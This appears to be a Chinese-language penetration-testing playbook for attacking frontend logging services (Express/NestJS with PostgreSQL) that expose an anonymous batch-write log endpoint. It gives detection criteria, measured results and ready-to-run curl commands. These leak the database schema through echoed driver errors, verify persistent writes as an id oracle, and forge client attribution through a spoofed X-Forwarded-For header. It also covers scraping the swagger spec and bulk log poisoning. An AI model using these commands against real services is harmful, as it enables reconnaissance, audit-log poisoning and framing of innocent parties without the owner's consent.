## 适用条件
目标为前端日志/埋点收集服务（Express/NestJS + Sequelize/pg + PostgreSQL），存在匿名可写的批量写日志接口（如 POST /api/logs/batchLog），响应 JSON 会把 driverError 原样回传，容器代码根路径常见 /app。

## 判据
1) 发一条会触发 DB 错误的记录（缺 NOT NULL 字段 / time 传 null 或非法值），若响应 200/201 且 body.data 内含 `query`、`parameters`、`driverError`（含 `schema`/`table`/`column`/`detail`/`routine`），即坐实详细错误回显。
2) 写入持久化验证：同一条带主键 id 的记录连发两次，`ON CONFLICT DO NOTHING` 下第一次回 `1 has been created.`、第二次回 `0 has been created.` —— 无读回接口时最可靠的落库证明，同时给出 id 存在性预言机。
3) 来源伪造验证：加 `X-Forwarded-For: 9.9.9.9` 再触发错误，看 `Failing row contains` 里的 clientip/country/region 是否跟着变。实测映射：1.1.1.1→Australia/Queensland、8.8.8.8→United States of America/California、10.0.0.5 与 203.0.113.7→"-"/"-"（本地 GeoIP 库对内网/保留段给空）、多值 `8.8.8.8, 9.9.9.9` 取第一个。Cloudflare 会拦伪造的 `CF-Connecting-IP`（403 error code:1000），XFF 由应用自己采信。
4) 工程量：单请求 300 条 / 107KB body 回 `300 has been created.`，0.15s，无速率/体积门槛（body-parser 默认 limit 被调大）→ 可批量投毒与压测审计管线。

## 结论口径（重要：能力上限）
这类面通常只能到「日志投毒 + schema 泄露 + 归属伪造 + 审计嫁祸」，不是 RCE：
- 值均以 $n 绑定参数提交；传引号、数组、对象 `{"$gt":""}` 都只作为参数值（实测报 22007/23502，不出 SQL 文本）；未知键被模型忽略（query 固定列清单），无列名拼接。
- 无读回路由时不要反复爆破：先取 swagger（/api-docs/swagger-ui-init.js 内嵌 swaggerDoc）确认 paths，再用 ffuf `-mc all -fc 404` 扫 /api 下日志名词即可定论。
- 错误路径还会回显 Express 堆栈与绝对路径（如 /app/node_modules/body-parser/lib/types/json.js:91），NODE_ENV 非 production；/health 常回 {"status":"ok","database":"connected"}。
- 落地口径：能写不能读、无文件参数 → 不构成 webshell/RCE，别把它登记成入口；用一条事实写清「仅写侧污染」即可。

## 命令
```
# 错误回显 + schema
curl -sk --noproxy '*' -X POST https://HOST/api/logs/batchLog -H 'Content-Type: application/json' \
  --data-binary '[{"namespace":"a'"'"'b\"c","level":"action","time":null}]'
# 落库验证（同 id 两次：1 / 0），descriptor 必须非空
curl -sk --noproxy '*' -X POST https://HOST/api/logs/batchLog -H 'Content-Type: application/json' \
  --data-binary '[{"id":"probe-1","namespace":"NS","level":"action","descriptor":"d","time":1762990000000}]'
# 归属伪造
curl -sk --noproxy '*' -X POST https://HOST/api/logs/batchLog -H 'Content-Type: application/json' \
  -H 'X-Forwarded-For: 1.1.1.1' --data-binary '[{"id":"probe-2","namespace":"NS","level":"action","time":null}]'
# swagger 规范（拿全部端点，别猜）
curl -sk --noproxy '*' https://HOST/api-docs/swagger-ui-init.js | sed -n '/swaggerDoc/,/customOptions/p'
```